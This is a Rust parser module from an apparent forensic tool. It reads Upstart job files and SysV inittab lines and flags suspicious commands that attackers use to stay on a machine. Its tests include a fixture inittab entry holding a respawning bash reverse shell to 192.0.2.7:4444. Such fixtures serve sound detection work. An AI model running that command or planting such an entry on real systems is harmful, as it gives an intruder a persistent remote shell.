//! `init_jobs`: what the init systems before systemd start. Upstart, on
//! Ubuntu up to 14.10, RHEL and CentOS 6 and ChromeOS, starts the jobs in
//! `/etc/init` (and each user's own in `~/.config/upstart`), on events,
//! and starts them again when they stop. SysV init's `/etc/inittab` runs
//! a command on entering a runlevel, and with `respawn` runs it again each
//! time it ends.
//!
//! Systemd has replaced both on most machines, but many older servers
//! still run Upstart or SysV init: a job or an inittab line added there
//! is a way to stay on the machine that a look at systemd's units does
//! not find. (The SysV scripts in
//! `/etc/init.d` are read in `initd_scripts`.)
//!
//! One entry for each Upstart job file and each inittab line:
//!   program       `upstart` or `sysvinit`
//!   job           the job's name (its file's name without `.conf`), or
//!                 the inittab line's identifier
//!   description   the job's description
//!   start_on, stop_on
//!                 the events that start and stop an Upstart job
//!   runlevels, action
//!                 an inittab line's runlevels and action (`respawn`,
//!                 `once`, `wait`, `sysinit`, `ctrlaltdel` ...)
//!   command       what the job runs: its `exec` line, or its `script`
//!                 block whole; an inittab line's command
//!   pre_start, post_start
//!                 what an Upstart job runs before and after it starts
//!   respawn       whether it is started again when it ends
//!   user          whom it runs as (`setuid`), where set
//!   environment   the variables it sets (`env`)
//!   manual        whether the job is set to start only when asked
//!                 (`manual`, often in a `.override` file)
//!   concern       a command that runs something from a folder anyone
//!                 can write to, fetches a script, decodes base64, or
//!                 wires a shell to the network
//!   line          the line an inittab entry is on

use forensickle_core::Platform;
use serde_json::{json, Map, Value};

use crate::mac_startup::{begin, failed, file_name, text_of};
use crate::{ParseError, Parser, SourceFile};

const FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "program",
    "job",
    "description",
    "start_on",
    "stop_on",
    "runlevels",
    "action",
    "command",
    "pre_start",
    "post_start",
    "respawn",
    "user",
    "environment",
    "manual",
    "concern",
    "line",
    "error",
];

pub struct InitJobs;

fn concern_of(commands: &[Option<&String>]) -> Option<String> {
    let mut said: Vec<String> = Vec::new();
    for command in commands.iter().flatten() {
        if let Some(found) = crate::linux_concern::command_concern(command) {
            for part in found.split("; ") {
                if !said.iter().any(|s| s == part) {
                    said.push(part.to_string());
                }
            }
        }
    }
    (!said.is_empty()).then(|| said.join("; "))
}

/// An Upstart job file: stanzas, and `script` blocks up to `end script`.
fn upstart(text: &str, job: &str) -> Map<String, Value> {
    let mut entry = Map::new();
    let mut command: Option<String> = None;
    let mut pre: Option<String> = None;
    let mut post: Option<String> = None;
    let mut environment: Vec<String> = Vec::new();
    let mut respawn = false;
    let mut manual = false;
    let lines: Vec<&str> = text.lines().collect();
    let mut at = 0;
    while at < lines.len() {
        let said = lines[at].trim();
        at += 1;
        if said.is_empty() || said.starts_with('#') {
            continue;
        }
        let (word, rest) = said
            .split_once(char::is_whitespace)
            .map(|(w, r)| (w, r.trim()))
            .unwrap_or((said, ""));
        // `start on` and `stop on` may go on over lines while their
        // brackets are open.
        let mut joined = rest.to_string();
        if word == "start" || word == "stop" {
            let mut open = joined.matches('(').count() as i64 - joined.matches(')').count() as i64;
            while open > 0 && at < lines.len() {
                let more = lines[at].trim();
                at += 1;
                open += more.matches('(').count() as i64 - more.matches(')').count() as i64;
                joined.push(' ');
                joined.push_str(more);
            }
        }
        let block = |at: &mut usize| -> String {
            let mut body = Vec::new();
            while *at < lines.len() {
                let line = lines[*at];
                *at += 1;
                if line.trim() == "end script" {
                    break;
                }
                body.push(line);
            }
            body.join("\n")
        };
        match (word, joined.as_str()) {
            ("description", text) => {
                entry.insert("description".into(), json!(text.trim_matches('"')));
            }
            ("start", text) if text.starts_with("on") => {
                entry.insert("start_on".into(), json!(text[2..].trim()));
            }
            ("stop", text) if text.starts_with("on") => {
                entry.insert("stop_on".into(), json!(text[2..].trim()));
            }
            ("exec", text) => command = Some(text.to_string()),
            ("script", _) => command = Some(block(&mut at)),
            ("pre-start" | "post-start", text) => {
                let body = if text == "script" {
                    block(&mut at)
                } else {
                    text.strip_prefix("exec").unwrap_or(text).trim().to_string()
                };
                if word == "pre-start" {
                    pre = Some(body);
                } else {
                    post = Some(body);
                }
            }
            ("pre-stop" | "post-stop", "script") => {
                block(&mut at);
            }
            ("respawn", text) if !text.starts_with("limit") => respawn = true,
            ("setuid", text) => {
                entry.insert("user".into(), json!(text));
            }
            ("env", text) => environment.push(text.to_string()),
            ("manual", _) => manual = true,
            _ => {}
        }
    }
    entry.insert("program".into(), json!("upstart"));
    entry.insert("job".into(), json!(job));
    entry.insert(
        "concern".into(),
        json!(concern_of(&[command.as_ref(), pre.as_ref(), post.as_ref()])),
    );
    entry.insert("command".into(), json!(command));
    entry.insert("pre_start".into(), json!(pre));
    entry.insert("post_start".into(), json!(post));
    entry.insert("respawn".into(), json!(respawn));
    entry.insert(
        "environment".into(),
        json!((!environment.is_empty()).then_some(environment)),
    );
    entry.insert("manual".into(), json!(manual));
    entry
}

fn inittab(text: &str, row: &mut dyn FnMut(Map<String, Value>)) {
    for (index, raw) in text.lines().enumerate() {
        let said = raw.trim();
        if said.is_empty() || said.starts_with('#') {
            continue;
        }
        let parts: Vec<&str> = said.splitn(4, ':').collect();
        if parts.len() < 4 {
            continue;
        }
        let command = parts[3].trim().to_string();
        let mut entry = Map::new();
        entry.insert("program".into(), json!("sysvinit"));
        entry.insert("job".into(), json!(parts[0]));
        entry.insert("runlevels".into(), json!(parts[1]));
        entry.insert("action".into(), json!(parts[2]));
        entry.insert("respawn".into(), json!(parts[2] == "respawn"));
        entry.insert("concern".into(), json!(concern_of(&[Some(&command)])));
        entry.insert(
            "command".into(),
            json!((!command.is_empty()).then_some(command)),
        );
        entry.insert("line".into(), json!(index + 1));
        row(entry);
    }
}

impl Parser for InitJobs {
    fn artifact_id(&self) -> &'static str {
        "init_jobs"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let path = source.original_path.as_str();
            let text = match text_of(source) {
                Ok(text) => text,
                Err(why) => {
                    entries.push(failed(source, FIELDS, why.to_string()));
                    continue;
                }
            };
            let mut row = |own: Map<String, Value>| {
                let mut entry = begin(source, FIELDS);
                entry.extend(own);
                entries.push(Value::Object(entry));
            };
            if path == "/etc/inittab" {
                inittab(&text, &mut row);
            } else {
                let name = file_name(path);
                let job = name
                    .strip_suffix(".conf")
                    .or_else(|| name.strip_suffix(".override"))
                    .unwrap_or(name);
                row(upstart(&text, job));
            }
        }
        Ok(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::assert_declared_fields;

    fn read(path: &str, text: &str) -> Vec<Value> {
        let source = SourceFile::from_bytes(path, text.as_bytes().to_vec());
        let entries = InitJobs.parse(&[source]).unwrap();
        assert_declared_fields("init_jobs", FIELDS, &entries);
        entries
    }

    #[test]
    fn an_upstart_job() {
        let entries = read(
            "/etc/init/lab-agent.conf",
            "# lab\ndescription \"Lab agent\"\nstart on (filesystem\n          and net-device-up IFACE!=lo)\nstop on runlevel [!2345]\nrespawn\nrespawn limit 10 5\nsetuid nobody\nenv LAB=1\npre-start script\n  mkdir -p /run/lab\nend script\nscript\n  exec /var/tmp/.lab/agent --quiet\nend script\n",
        );
        assert_eq!(entries.len(), 1);
        let job = &entries[0];
        assert_eq!(job["program"], "upstart");
        assert_eq!(job["job"], "lab-agent");
        assert_eq!(job["description"], "Lab agent");
        assert_eq!(job["start_on"], "(filesystem and net-device-up IFACE!=lo)");
        assert_eq!(job["stop_on"], "runlevel [!2345]");
        assert_eq!(job["respawn"], true);
        assert_eq!(job["user"], "nobody");
        assert_eq!(job["environment"], json!(["LAB=1"]));
        assert_eq!(job["pre_start"], "  mkdir -p /run/lab");
        assert_eq!(job["command"], "  exec /var/tmp/.lab/agent --quiet");
        assert_eq!(
            job["concern"],
            "runs something from a folder anyone can write to"
        );
        assert_eq!(job["manual"], false);

        let off = read("/etc/init/lab-agent.override", "manual\n");
        assert_eq!(off[0]["job"], "lab-agent");
        assert_eq!(off[0]["manual"], true);
    }

    #[test]
    fn inittab_lines() {
        let entries = read(
            "/etc/inittab",
            "id:3:initdefault:\nsi::sysinit:/etc/rc.d/rc.sysinit\n1:2345:respawn:/sbin/mingetty tty1\nlb:2345:respawn:/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/4444 0>&1'\n",
        );
        assert_eq!(entries.len(), 4);
        assert_eq!(entries[0]["action"], "initdefault");
        assert_eq!(entries[0]["command"], Value::Null);
        assert_eq!(entries[2]["respawn"], true);
        assert_eq!(entries[2]["runlevels"], "2345");
        assert_eq!(entries[3]["concern"], "wires a shell to the network");
        assert_eq!(entries[3]["line"], 4);
    }
}
